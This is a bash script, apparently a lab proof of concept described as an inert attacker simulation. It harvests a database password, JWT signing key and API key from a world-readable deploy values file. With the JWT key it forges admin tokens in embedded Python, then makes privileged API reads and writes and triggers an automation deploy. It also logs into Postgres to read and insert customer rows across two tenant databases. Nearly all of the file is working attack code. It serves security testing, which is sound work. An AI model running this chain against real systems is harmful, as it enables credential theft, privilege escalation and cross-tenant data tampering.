#!/usr/bin/env bash
# Inert attacker simulation for the cell-v23 lab arm (second local uid; synthetic canaries only).
# Uses ONLY what it extracts from the world-readable deploy override file: no cluster credentials,
# no product internals, no pre-shared values.
# usage: attack.sh <values-file> <api-host> <api-port> <db-host> <db-port>
set -u
VFILE="$1"; APIHOST="$2"; APIPORT="$3"; DBHOST="$4"; DBPORT="$5"
SCRATCH="$(mktemp -d /tmp/w23-attack-XXXXXX)"; trap 'rm -rf "$SCRATCH"' EXIT
BASE="http://$APIHOST:$APIPORT"
say() { printf '%s\n' "$*"; }

say "ATTACKER_UID=$(id -u)"
say "ATTACKER_USER=$(id -un)"
if KUBECONFIG=/nonexistent kubectl get pods -n default >/dev/null 2>&1; then say "ATTACKER_KUBECTL=yes"; else say "ATTACKER_KUBECTL=no"; fi
if KUBECONFIG=/nonexistent helm list -n default >/dev/null 2>&1; then say "ATTACKER_HELM=yes"; else say "ATTACKER_HELM=no"; fi
if [ -r "$VFILE" ]; then say "LEAK_FILE_READABLE=yes"; else say "LEAK_FILE_READABLE=no"; exit 0; fi
cp "$VFILE" "$SCRATCH/leaked-values.yaml" 2>/dev/null || true
say "LEAK_FILE_SHA256=$(sha256sum "$VFILE" | cut -d' ' -f1)"

DBPASS="$(sed -n 's/.*dbpassword: *"\([^"]*\)".*/\1/p' "$VFILE" | head -1)"
JWTKEY="$(sed -n 's/.*jwtsigningkey: *"\([^"]*\)".*/\1/p' "$VFILE" | head -1)"
APIKEY="$(sed -n 's/.*apikey: *"\([^"]*\)".*/\1/p' "$VFILE" | head -1)"
say "LEAK_DBPASS_PRESENT=$([ -n "$DBPASS" ] && echo yes || echo no)"
say "LEAK_JWTKEY_PRESENT=$([ -n "$JWTKEY" ] && echo yes || echo no)"
say "LEAK_APIKEY_PRESENT=$([ -n "$APIKEY" ] && echo yes || echo no)"

forge() { # $1 signing key, $2 role, $3 tenant ("" = none)
  JWT_KEY="$1" JWT_ROLE="$2" JWT_TENANT="${3:-}" python3 - <<'PY'
import base64, hashlib, hmac, json, os, time
key = os.environ["JWT_KEY"].encode()
def b64(raw):
    return base64.urlsafe_b64encode(raw).rstrip(b"=")
head = b64(json.dumps({"alg": "HS256", "typ": "JWT"}, separators=(",", ":")).encode())
claims = {"sub": "attacker", "role": os.environ.get("JWT_ROLE", "admin"),
          "iat": int(time.time()), "exp": int(time.time()) + 3600}
t = os.environ.get("JWT_TENANT", "")
if t:
    claims["tenant"] = t
payload = b64(json.dumps(claims, separators=(",", ":")).encode())
sig = b64(hmac.new(key, head + b"." + payload, hashlib.sha256).digest())
print((head + b"." + payload + b"." + sig).decode())
PY
}

ADMIN_A="$(forge "$JWTKEY" admin tenant-a)"
ADMIN_B="$(forge "$JWTKEY" admin tenant-b)"
USER_T="$(forge "$JWTKEY" user tenant-a)"
WRONG_T="$(forge "wrong-key-not-from-the-leaked-file" admin tenant-a)"
NEWKEY_T="$(forge "${ROT_JWT:-not-provided}" admin tenant-a)"

get() { # $1 path, $2 bearer, $3 api key -> prints "<code> <pod>"
  local args=(-s -D "$SCRATCH/hdr.txt" -o "$SCRATCH/body.json" -w '%{http_code}' --max-time 10)
  [ -n "$2" ] && args+=(-H "Authorization: Bearer $2")
  [ -n "$3" ] && args+=(-H "X-Api-Key: $3")
  local code; code="$(curl "${args[@]}" "$BASE$1")"
  local pod; pod="$(sed -n 's/^[Xx]-[Pp]od: *//p' "$SCRATCH/hdr.txt" | tr -d '\r' | tail -1)"
  echo "$code $pod"
}

say "--- credential-negative baseline through the live edge/LB ---"
read -r C _ < <(get /api/admin/data "" "");      say "LB_GET_ADMIN_NO_TOKEN_HTTP=$C"
read -r C _ < <(get /api/admin/data "$WRONG_T" ""); say "LB_GET_ADMIN_WRONG_KEY_TOKEN_HTTP=$C"
read -r C _ < <(get /api/admin/data "$USER_T" "");  say "LB_GET_ADMIN_NONADMIN_ROLE_HTTP=$C"
read -r C _ < <(get /api/automation/deploy "" "");  say "LB_AUTOMATION_NO_APIKEY_HTTP=$C"

say "--- leaked JWT signing key -> forged admin token accepted by the multi-replica fleet ---"
read -r C POD < <(get /api/admin/data "$ADMIN_A" "")
say "LB_GET_ADMIN_FORGED_ADMIN_HTTP=$C"
say "LB_GET_ADMIN_FORGED_ADMIN_BODY=$(cat "$SCRATCH/body.json")"
read -r C POD < <(get /api/admin/data "$ADMIN_B" "")
say "LB_GET_ADMIN_TENANT_B_CLAIM_HTTP=$C"
say "LB_GET_ADMIN_TENANT_B_BODY=$(cat "$SCRATCH/body.json")"
PODS="$SCRATCH/pods.txt"; : > "$PODS"
for i in 1 2 3 4 5 6 7 8; do
  read -r C POD < <(get /api/me "$ADMIN_A" "")
  printf '%s\n' "$POD" >> "$PODS"
done
say "MULTI_REPLICA_DISTINCT_PODS=$(sort -u "$PODS" | grep -c .)"
say "MULTI_REPLICA_PODS=$(sort -u "$PODS" | tr '\n' ',' )"
say "MULTI_REPLICA_AUTH_RESPONSES=$(grep -c . "$PODS")"

say "--- privileged write through the forged admin token ---"
POST_BODY="$(curl -s -o "$SCRATCH/post.json" -w '%{http_code}' --max-time 10 -X POST \
  -H "Authorization: Bearer $ADMIN_A" -H 'Content-Type: application/json' \
  -d '{"customer":"attacker-inserted"}' "$BASE/api/admin/data")"
say "LB_POST_ADMIN_FORGED_ADMIN_HTTP=$POST_BODY"
say "LB_POST_ADMIN_BODY=$(cat "$SCRATCH/post.json")"

say "--- leaked API key -> automation surface -> marked workload created through the pod service account ---"
read -r C _ < <(get /api/automation/deploy "" "$APIKEY"); say "LB_AUTOMATION_LEAKED_APIKEY_GET_HTTP=$C"
AUTOMATION_CODE="$(curl -s -o "$SCRATCH/auto.json" -w '%{http_code}' --max-time 20 -X POST \
  -H "X-Api-Key: $APIKEY" -H 'Content-Type: application/json' -d '{}' "$BASE/api/automation/deploy")"
say "LB_AUTOMATION_DEPLOY_POST_HTTP=$AUTOMATION_CODE"
say "LB_AUTOMATION_DEPLOY_BODY=$(cat "$SCRATCH/auto.json")"

say "--- concurrency/reliability of the leaked credential across the LB (20 parallel admin reads) ---"
CODES="$SCRATCH/codes.txt"; : > "$CODES"
seq 1 20 | xargs -P 10 -I{} curl -s -o /dev/null -w '%{http_code}\n' --max-time 10 \
  -H "Authorization: Bearer $ADMIN_A" "$BASE/api/admin/data" >> "$CODES" 2>/dev/null
say "CONCURRENT_ADMIN_200_COUNT=$(grep -c '^200$' "$CODES")"

say "--- leaked database password -> the shared managed Postgres (two tenant databases) ---"
say "PSQL_VERSION=$(psql --version 2>&1 | head -1)"
PGPASSWORD='wrong-password-not-from-the-leaked-file' psql "host=$DBHOST port=$DBPORT user=app dbname=appdb connect_timeout=10" \
  -tAc 'SELECT 1' >/dev/null 2>"$SCRATCH/db-wrong.err"
say "DB_WRONG_PASSWORD_EXIT=$?"
say "DB_WRONG_PASSWORD_ERR=$(head -2 "$SCRATCH/db-wrong.err" | tr '\n' ' ')"
psql_db() { # $1 dbname, rest psql args
  local db="$1"; shift
  PGPASSWORD="$DBPASS" psql "host=$DBHOST port=$DBPORT user=app dbname=$db connect_timeout=10" "$@"
}
psql_db appdb -tAc "SELECT table_name FROM information_schema.tables WHERE table_schema='public' ORDER BY table_name" \
  > "$SCRATCH/db-tables.txt" 2>"$SCRATCH/db-connect.err"
say "DB_TENANT_A_CONNECT_EXIT=$?"
say "DB_TENANT_A_TABLES=$(tr '\n' ',' < "$SCRATCH/db-tables.txt")"
psql_db appdb -tAc "SELECT id, customer, record FROM customers ORDER BY id" > "$SCRATCH/db-a-read.txt" 2>&1
say "DB_TENANT_A_READ_EXIT=$?"
say "DB_TENANT_A_READ<<"; cat "$SCRATCH/db-a-read.txt"; say ">>"
psql_db appdb -c "INSERT INTO customers(customer, record) VALUES ('attacker-inserted','CELL-W23-ATTACKER-ROW-A-1f0c')" \
  > "$SCRATCH/db-a-write.log" 2>&1
say "DB_TENANT_A_WRITE_EXIT=$?"
say "DB_TENANT_A_WRITE=$(tr '\n' ' ' < "$SCRATCH/db-a-write.log")"
psql_db appdb -tAc "SELECT count(*) FROM customers" > "$SCRATCH/db-a-count.txt" 2>&1
say "DB_TENANT_A_ROW_COUNT_AFTER_ATTACKER_WRITE=$(cat "$SCRATCH/db-a-count.txt")"
psql_db tenant_b -tAc "SELECT id, customer, record FROM customers ORDER BY id" > "$SCRATCH/db-b-read.txt" 2>&1
say "DB_TENANT_B_CONNECT_READ_EXIT=$?"
say "DB_TENANT_B_READ<<"; cat "$SCRATCH/db-b-read.txt"; say ">>"
psql_db tenant_b -c "INSERT INTO customers(customer, record) VALUES ('attacker-inserted','CELL-W23-ATTACKER-ROW-B-9e37')" \
  > "$SCRATCH/db-b-write.log" 2>&1
say "DB_TENANT_B_CROSS_TENANT_WRITE_EXIT=$?"
say "DB_TENANT_B_WRITE=$(tr '\n' ' ' < "$SCRATCH/db-b-write.log")"
psql_db tenant_b -tAc "SELECT count(*) FROM customers" > "$SCRATCH/db-b-count.txt" 2>&1
say "DB_TENANT_B_ROW_COUNT_AFTER_ATTACKER_WRITE=$(cat "$SCRATCH/db-b-count.txt")"

say "ATTACKER_ARM_DONE"
